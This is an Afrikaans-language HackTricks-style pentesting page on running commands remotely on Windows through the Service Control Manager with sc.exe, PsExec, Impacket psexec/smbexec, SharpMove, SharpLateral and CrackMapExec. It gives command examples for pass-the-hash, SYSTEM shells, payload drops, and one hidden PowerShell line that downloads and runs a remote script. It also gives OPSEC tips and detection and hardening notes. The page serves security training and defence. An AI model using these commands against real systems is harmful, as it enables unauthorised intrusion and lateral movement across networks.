# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>Afgeleë diensuitvoering (PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>Hoe werk dit

Hierdie tegnieke misbruik die Windows Service Control Manager (SCM) op afstand oor SMB/RPC om opdragte op ’n teikenrekenaar uit te voer. Die Service Control Manager Remote Protocol (SCMR) is die RPC-gebaseerde koppelvlak om Windows-dienste op ’n afgeleë rekenaar op te stel en te beheer. Met voldoende toestemmings kan ’n operateur ’n diens skep of herkonfigureer waarvan die binêre pad ’n opdrag bevat, en dan daardie diens begin om dit op afstand uit te voer.<sup>[[5]](#references)</sup> Die algemene proses is:

1. Meld by die teiken aan oor SMB/RPC (TCP/445); kry toegang tot die ADMIN$-deel indien die gekose variant ’n lêer daar moet plaas of uitvoer daaruit moet ophaal.
2. Kopieer ’n uitvoerbare lêer of spesifiseer ’n LOLBAS-opdragreël wat die diens sal uitvoer.
3. Skep ’n diens op afstand via SCM (MS-SCMR oor \PIPE\svcctl) wat na daardie opdrag of binêre lêer wys.
4. Begin die diens om die loonvrag uit te voer en vang opsioneel stdin/stdout via ’n benoemde pyp vas.
5. Stop die diens en maak skoon (vee die diens en enige afgelaaide binêre lêers uit).

Requirements/prereqs:
- Plaaslike administrateur op die teiken (SeCreateServicePrivilege) of uitdruklike regte om dienste op die teiken te skep.
- SMB (445) moet bereikbaar wees en Afgeleë diensbestuur moet deur die gasheer se firewall toegelaat word; ADMIN$ moet beskikbaar wees vir variante wat dit gebruik om ’n lêer te plaas of uitvoer op te haal.
- UAC-afgeleëbeperkings: met plaaslike rekeninge kan tokenfiltrering administrateurtoegang oor die netwerk blokkeer, tensy die ingeboude Administrator gebruik word of LocalAccountTokenFilterPolicy=1 gestel is.
- Kerberos teenoor NTLM: die gebruik van ’n gasheernaam/FQDN maak Kerberos moontlik; om met ’n IP-adres te koppel, val dikwels terug na NTLM (en kan in versterkte omgewings geblokkeer word).

As geen diensrekening gespesifiseer word nie, gebruik `CreateService` `LocalSystem`, wat uitgebreide plaaslike regte het. Dit verklaar die groot impak van suksesvolle SCM-uitvoering. Dit deaktiveer nie vanself UAC of Microsoft Defender nie: die oproeper benodig steeds SCM-regte op afstand, en eindpuntbeheermaatreëls kan die diens of loonvrag inspekteer of blokkeer.<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>Handmatige ScExec/WinExec via sc.exe

Die volgende wys ’n minimale benadering om ’n diens te skep. Die diensbeeld kan ’n afgelaaide EXE of ’n LOLBAS soos cmd.exe of powershell.exe wees.

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- Verwag ’n uittelfout wanneer ’n nie-diens-EXE begin word; uitvoering vind steeds plaas.
- Om OPSEC-vriendeliker te bly, verkies lêerlose opdragte (cmd /c, powershell -enc) of vee afgelaaide artefakte uit.

Vind meer gedetailleerde stappe in: https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>Gereedskap en voorbeelde

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>Sysinternals se PsExec.exe

- Klassieke administrasiehulpmiddel wat SMB gebruik om PSEXESVC.exe na ADMIN$ te kopieer, ’n tydelike diens te installeer (standaardnaam PSEXESVC) en I/O oor benoemde pype te stuur.
- Voorbeeldgebruik:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- Jy kan dit direk vanaf Sysinternals Live via WebDAV laat loop:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

OPSEC
- Laat diensinstallasie- en -deïnstallasiegebeurtenisse agter (diensnaam is dikwels PSEXESVC, tensy -r gebruik word) en skep C:\Windows\PSEXESVC.exe tydens uitvoering.

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (PsExec-agtig)

- Gebruik ’n ingebedde RemCom-agtige diens. Kopieer ’n tydelike diensbinêre lêer (gewoonlik met ’n ewekansige naam) via ADMIN$, skep ’n diens (standaardnaam is dikwels RemComSvc) en stuur I/O oor ’n benoemde pyp.

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

Op Kali kan die Impacket-voorbeelde onder `/usr/share/doc/python3-impacket/examples/` geleë wees. As geen wagwoord verskaf word nie, vra die nutsprogram daarvoor. Impacket se `-k` versoek Kerberos-verifikasie in plaas van NTLM, gewoonlik met die huidige geloofsbronskas of verskafde geloofsbronne.

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

Artefakte
- Tydelike EXE in C:\Windows\ (8 ewekansige karakters). Die diensnaam is standaard RemComSvc, tensy dit verander word.

### Impacket smbexec.py (SMBExec)

- Skep ’n tydelike diens wat cmd.exe laat loop en ’n benoemde pyp vir I/O gebruik. Vermy gewoonlik die aflaai van ’n volledige EXE-loonvrag; die uitvoering van opdragte is semi-interaktief.

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral en SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral) (C#) implementeer verskeie laterale bewegingsmetodes, insluitend diensgebaseerde uitvoering.

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove) ondersteun geverifieerde afstanduitvoering via SCM en verskeie ander Windows-meganismes, insluitend die wysiging/skep van dienste.

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- Jy kan ook CrackMapExec gebruik om via verskillende agterente uit te voer (psexec/smbexec/wmiexec):

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>SCMExec met SharpMove

Die SCM-aksie skep ’n diens met die naam `WindowsDebug` en wys dit na ’n loonvrag wat reeds op die afgeleë gasheer beskikbaar is.<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, opsporing en artefakte

Tipiese gasheer-/netwerkartefakte wanneer PsExec-agtige tegnieke gebruik word:
- Sekuriteit 4624 (aanmeldtipe 3) en 4672 (spesiale regte) op die teiken vir die administrateurrekening wat gebruik is.
- Sekuriteit 5140/5145 Lêerdeling- en Gedetailleerde lêerdeling-gebeurtenisse wat ADMIN$-toegang en die skep/skryf van diensbinêre lêers (bv. PSEXESVC.exe of ’n ewekansige .exe van 8 karakters) toon.
- **Stelsel** 7045 van Service Control Manager vir diensinstallasie op die teiken: name soos PSEXESVC, RemComSvc of pasgemaakte name (`-r` / `-service-name`). Dit bewys dat ’n diens geïnstalleer is, nie dat sy programlêer uitgevoer is nie. Vergelyk die tydstempel en beeldpad met prosesgebeurtenisse of ’n ooreenstemmende diensbeeld-voorafhaalinskrywing, indien beskikbaar.<sup>[[4]](#references)</sup>
- Sysmon 1 (Process Create) vir services.exe of die diensbeeld, 3 (Network Connect), 11 (File Create) in C:\Windows\, 17/18 (Pipe Created/Connected) vir pype soos \\.\pipe\psexesvc, \\.\pipe\remcom_*, of ewekansige ekwivalente.
- Registerartefak vir Sysinternals EULA: HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1 op die operateurgasheer (indien nie onderdruk nie).

Idees vir opsporing
- Stel ’n waarskuwing in vir diensinstallasies waar die ImagePath cmd.exe /c, powershell.exe of TEMP-liggings insluit.
- Soek na prosesskeppings waar ParentImage C:\Windows\PSEXESVC.exe is, of na kinders van services.exe wat as LOCAL SYSTEM loop en dopgehou uitvoer.
- Merk benoemde pype wat eindig op -stdin/-stdout/-stderr of bekende PsExec-kloonpypname.

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>Probleemoplossing van algemene foute
- Toegang geweier (5) wanneer dienste geskep word: nie werklik plaaslike administrateur nie, UAC-afstandbeperkings vir plaaslike rekeninge, of EDR-peuterbeskerming op die diensbinêre pad.
- `The network path was not found (53)` of kon nie aan ADMIN$ koppel nie: ’n brandmuur blokkeer SMB/RPC of administratiewe delings is gedeaktiveer.
- Kerberos misluk, maar NTLM word geblokkeer: koppel met die gasheernaam/FQDN (nie IP nie), maak seker dat die SPN’s korrek is, of verskaf -k/-no-pass saam met kaartjies wanneer Impacket gebruik word.
- Die diens se begintyd loop uit, maar die loonvrag het uitgevoer: dit is te wagte as dit nie ’n werklike diensbinêre lêer is nie; skryf die afvoer na ’n lêer of gebruik smbexec vir regstreekse I/O.

## <span class="translation-source-anchor" id="hardening-notes"></span>Verhardingsnotas
- Windows 11 24H2 en Windows Server 2025 vereis SMB-ondertekening by verstek vir uitgaande (en Windows 11 ook inkomende) verbindings. Dit verhinder nie wettige PsExec-gebruik met geldige geloofsbriewe nie, maar voorkom misbruik van SMB-aflos sonder ondertekening en kan toestelle raak wat nie ondertekening ondersteun nie.<sup>[[2]](#references)</sup>
- Die nuwe NTLM-blokkering vir SMB-kliënte (Windows 11 24H2/Server 2025) kan NTLM-terugval verhinder wanneer daar met ’n IP-adres of met bedieners wat nie Kerberos gebruik nie, gekoppel word. In verhardde omgewings sal dit NTLM-gebaseerde PsExec/SMBExec laat faal; gebruik Kerberos (gasheernaam/FQDN) of stel uitsonderings op indien dit wettiglik nodig is.<sup>[[2]](#references)</sup>
- Beginsel van minste voorreg: beperk lidmaatskap van plaaslike administrateurs, verkies Just-in-Time/Just-Enough Admin, dwing LAPS af, en monitor/waarsku oor 7045-diensinstallasies.

## <span class="translation-source-anchor" id="see-also"></span>Sien ook

- WMI-gebaseerde afstanduitvoering (dikwels meer lêerloos):

{{#ref}}
./wmiexec.md
{{#endref}}

- WinRM-gebaseerde afstanduitvoering:

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [PsExec - Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [SMB-sekuriteitsverharding in Windows Server 2025 en Windows 11](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [Gebruik geloofsbriewe om Windows-rekenaars oor te neem - Deel 2 (PSExec en Dienste)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft – Foutspoor onverwagte herbeginsels met behulp van stelselgebeurtenislogboeke](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Microsoft Open Specifications - Oorsig van die Service Control Manager-afstandprotokol](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub - SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn - LocalSystem-rekening](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn - `CreateService`-funksie](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
